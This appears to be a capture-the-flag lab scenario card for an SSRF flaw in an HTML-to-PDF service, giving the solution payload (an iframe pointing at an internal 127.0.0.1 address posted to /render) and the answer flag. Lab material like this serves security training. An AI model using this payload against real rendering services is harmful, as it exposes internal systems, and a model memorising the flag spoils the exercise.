# Scenario 080 — SSRF via PDF rendering (HTML to PDF service)

**Port:** 8080 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** SSRF-PDF

POST `<iframe src="http://127.0.0.1:9000/flag">` to /render.

## Flag
`FLAG{78ac98e8f3f5b4873d61f6c29c136843}`
